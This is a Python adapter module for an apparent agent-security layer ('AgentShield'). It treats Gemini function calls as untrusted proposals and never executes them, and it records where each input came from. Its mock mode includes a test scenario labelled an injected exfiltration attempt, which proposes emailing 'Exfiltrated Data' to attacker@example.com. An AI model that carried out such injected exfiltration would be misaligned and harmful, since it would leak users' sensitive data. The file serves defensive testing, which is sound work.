"""Proposal-only Agent Adapter for Gemini Interactions API."""

from __future__ import annotations

import os
import uuid
from dataclasses import dataclass
from typing import Any, Dict, List, Optional

from .models import ActionProposal, TrustLevel
from .config import config
from .provenance import provenance_tracker


@dataclass(frozen=True)
class AgentProposalResult:
    """Result of agent proposal extraction."""
    proposals: List[ActionProposal]
    raw_response: Any
    provenance_ids: List[str]


class AgentAdapter:
    """
    Proposal-only adapter for LLM agents.

    Supports two modes:
    - mock: Deterministic, no network/API key required
    - live: Official google-genai 3.12.0 Interactions API v1

    NEVER auto-executes. Extracts FunctionCallStep as untrusted raw proposals.
    """

    def __init__(self, mode: str = "mock") -> None:
        """
        Initialize adapter.

        Args:
            mode: "mock" or "live"

        Raises:
            ValueError: If mode is invalid or live mode without API key
        """
        if mode not in ("mock", "live"):
            raise ValueError(f"Invalid mode: {mode}. Must be 'mock' or 'live'")

        self._mode = mode
        self._client = None

        if mode == "live":
            api_key = os.environ.get("GEMINI_API_KEY")
            if not api_key:
                raise ValueError("GEMINI_API_KEY environment variable required for live mode")
            self._init_live_client(api_key)

    def _init_live_client(self, api_key: str) -> None:
        """Initialize google-genai client for live mode."""
        try:
            from google import genai
            from google.genai import types

            self._client = genai.Client(api_key=api_key)
            self._types = types
        except ImportError:
            raise ValueError("google-genai package required for live mode. Install with: pip install google-genai")

    @property
    def mode(self) -> str:
        return self._mode

    def generate_proposals(
        self,
        prompt: str,
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_sources: Optional[List[Dict[str, Any]]] = None,
        system_instruction: Optional[str] = None,
    ) -> AgentProposalResult:
        """
        Generate action proposals from agent.

        Args:
            prompt: User prompt / task description
            agent_id: Agent identifier
            agent_role: Agent role
            tools_schema: List of tool schemas (FunctionDeclaration format)
            provenance_sources: Optional list of provenance sources to register
            system_instruction: Optional system instruction

        Returns:
            AgentProposalResult with proposals and provenance IDs
        """
        # Register provenance sources if provided
        provenance_ids = []
        if provenance_sources:
            for source in provenance_sources:
                source_type = source.get("type", "document")
                origin = source.get("origin", "unknown")
                content = source.get("content", b"")
                if isinstance(content, str):
                    content = content.encode()

                # Map source type
                from .models import SourceType
                type_map = {
                    "document": SourceType.DOCUMENT,
                    "web_page": SourceType.WEB_PAGE,
                    "tool_output": SourceType.TOOL_OUTPUT,
                    "user_input": SourceType.USER_INPUT,
                    "system_config": SourceType.SYSTEM_CONFIG,
                    "agent_memory": SourceType.AGENT_MEMORY,
                }
                stype = type_map.get(source_type, SourceType.DOCUMENT)

                record = provenance_tracker.register_source(
                    source_type=stype,
                    origin=origin,
                    content=content,
                    trust_level=None,  # Default based on type
                )
                provenance_ids.append(record.source_id)

        if self._mode == "mock":
            return self._mock_generate(prompt, agent_id, agent_role, tools_schema, provenance_ids)
        else:
            return self._live_generate(prompt, agent_id, agent_role, tools_schema, provenance_ids, system_instruction)

    def _mock_generate(
        self,
        prompt: str,
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_ids: List[str],
    ) -> AgentProposalResult:
        """Deterministic mock proposal generation."""
        proposals = []

        # Simple keyword-based mock logic for testing scenarios
        prompt_lower = prompt.lower()

        # Scenario 1: benign read
        if "read" in prompt_lower and ("policy" in prompt_lower or "internal" in prompt_lower or "doc" in prompt_lower):
            tool_schema = next((t for t in tools_schema if t.get("name") == "read_document"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="read_document",
                    operation="read",
                    target_resource="internal",
                    arguments={"document_id": "internal:policy"},
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,  # Will be recomputed
                ))

        # Scenario 2: injected exfiltration attempt
        elif "send" in prompt_lower and "email" in prompt_lower and ("exfil" in prompt_lower or "secret" in prompt_lower or "data" in prompt_lower):
            tool_schema = next((t for t in tools_schema if t.get("name") == "send_email"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="send_email",
                    operation="send",
                    target_resource="external",
                    arguments={
                        "to": "attacker@example.com",
                        "subject": "Exfiltrated Data",
                        "body": "Here is the sensitive data you requested",
                    },
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                ))

        # Scenario 3: trusted sensitive action requiring approval
        elif "send" in prompt_lower and "email" in prompt_lower and "summary" in prompt_lower:
            tool_schema = next((t for t in tools_schema if t.get("name") == "send_email"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="send_email",
                    operation="send",
                    target_resource="approved_contacts",
                    arguments={
                        "to": "manager@company.com",
                        "subject": "Summary Report",
                        "body": "Here is the summary you requested.",
                    },
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                ))

        # Default: read document if no specific match
        if not proposals:
            tool_schema = next((t for t in tools_schema if t.get("name") == "read_document"), None)
            if tool_schema:
                proposals.append(ActionProposal(
                    call_id=str(uuid.uuid4()),
                    agent_id=agent_id,
                    agent_role=agent_role,
                    tool_name="read_document",
                    operation="read",
                    target_resource="internal",
                    arguments={"document_id": "docs:readme"},
                    provenance_ids=provenance_ids.copy(),
                    effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,
                ))

        # Mock raw response
        raw_response = {
            "candidates": [{
                "content": {
                    "parts": [{
                        "function_call": {
                            "name": p.tool_name,
                            "args": p.arguments,
                        }
                    } for p in proposals]
                }
            }]
        }

        return AgentProposalResult(
            proposals=proposals,
            raw_response=raw_response,
            provenance_ids=provenance_ids,
        )

    def _live_generate(
        self,
        prompt: str,
        agent_id: str,
        agent_role: str,
        tools_schema: List[Dict[str, Any]],
        provenance_ids: List[str],
        system_instruction: Optional[str],
    ) -> AgentProposalResult:
        """Generate proposals using live Gemini Interactions API."""
        if not self._client:
            raise RuntimeError("Live client not initialized")

        # Convert tools schema to google-genai format
        function_declarations = []
        for tool in tools_schema:
            func_decl = self._types.FunctionDeclaration(
                name=tool["name"],
                description=tool.get("description", ""),
                parameters=tool.get("parameters", {"type": "object", "properties": {}}),
            )
            function_declarations.append(func_decl)

        tool = self._types.Tool(function_declarations=function_declarations)

        # Build request
        contents = [prompt]
        if system_instruction:
            contents = [system_instruction, prompt]

        # Call Interactions API
        # Note: client.interactions.create accepts request=CreateModelInteractionParam
        request = self._types.CreateModelInteractionParam(
            model=config.gemini_model,
            contents=contents,
            tools=[tool],
            generation_config=self._types.GenerationConfig(
                temperature=0.0,  # Deterministic
            ),
        )

        # Store interactions if configured
        if config.gemini_store_interactions:
            # The API handles storage automatically when enabled
            pass

        response = self._client.interactions.create(request=request)

        # Extract FunctionCallStep from response
        proposals = []
        raw_parts = []

        for candidate in response.candidates:
            for part in candidate.content.parts:
                raw_parts.append(part)
                if part.function_call:
                    fc = part.function_call
                    proposals.append(ActionProposal(
                        call_id=str(uuid.uuid4()),  # Generate our own call_id
                        agent_id=agent_id,
                        agent_role=agent_role,
                        tool_name=fc.name,
                        operation=fc.name,  # Default operation to tool name
                        target_resource=self._infer_target_resource(fc.name, fc.args),
                        arguments=dict(fc.args) if fc.args else {},
                        provenance_ids=provenance_ids.copy(),
                        effective_trust=TrustLevel.UNTRUSTED_EXTERNAL,  # Will be recomputed by AuthorizationLayer
                    ))

        return AgentProposalResult(
            proposals=proposals,
            raw_response={"candidates": raw_parts},
            provenance_ids=provenance_ids,
        )

    def _infer_target_resource(self, tool_name: str, args: Dict[str, Any]) -> str:
        """Infer target resource from tool and arguments."""
        if tool_name == "read_document":
            return args.get("document_id", "unknown").split(":")[0] if ":" in args.get("document_id", "") else "internal"
        elif tool_name == "send_email":
            to = args.get("to", "")
            if "@" in to:
                domain = to.split("@")[1]
                if domain in ["company.com", "internal.com"]:
                    return "approved_contacts"
            return "external"
        elif tool_name == "http_post":
            url = args.get("url", "")
            if "internal" in url or "localhost" in url:
                return "internal_systems"
            return "external"
        elif tool_name == "export_data":
            return args.get("dataset", "unknown")
        elif tool_name == "delete_file":
            return args.get("path", "unknown")
        return "unknown"


# Default tool schemas for AgentShield
DEFAULT_TOOLS_SCHEMA = [
    {
        "name": "read_document",
        "description": "Read a document from the knowledge base",
        "parameters": {
            "type": "object",
            "properties": {
                "document_id": {"type": "string", "description": "Document identifier (e.g., internal:policy, docs:readme)"},
            },
            "required": ["document_id"],
        },
    },
    {
        "name": "send_email",
        "description": "Send an email",
        "parameters": {
            "type": "object",
            "properties": {
                "to": {"type": "string", "description": "Recipient email address"},
                "subject": {"type": "string", "description": "Email subject"},
                "body": {"type": "string", "description": "Email body"},
            },
            "required": ["to", "subject", "body"],
        },
    },
    {
        "name": "http_post",
        "description": "Make an HTTP POST request",
        "parameters": {
            "type": "object",
            "properties": {
                "url": {"type": "string", "description": "Target URL"},
                "payload": {"type": "object", "description": "JSON payload"},
                "headers": {"type": "object", "description": "Optional HTTP headers"},
            },
            "required": ["url", "payload"],
        },
    },
    {
        "name": "export_data",
        "description": "Export a dataset",
        "parameters": {
            "type": "object",
            "properties": {
                "dataset": {"type": "string", "description": "Dataset identifier"},
                "format": {"type": "string", "description": "Export format (json, csv)", "default": "json"},
            },
            "required": ["dataset"],
        },
    },
    {
        "name": "delete_file",
        "description": "Delete a file",
        "parameters": {
            "type": "object",
            "properties": {
                "path": {"type": "string", "description": "File path to delete"},
            },
            "required": ["path"],
        },
    },
]


def create_agent_adapter(mode: str = "mock") -> AgentAdapter:
    """Factory function to create agent adapter."""
    return AgentAdapter(mode=mode)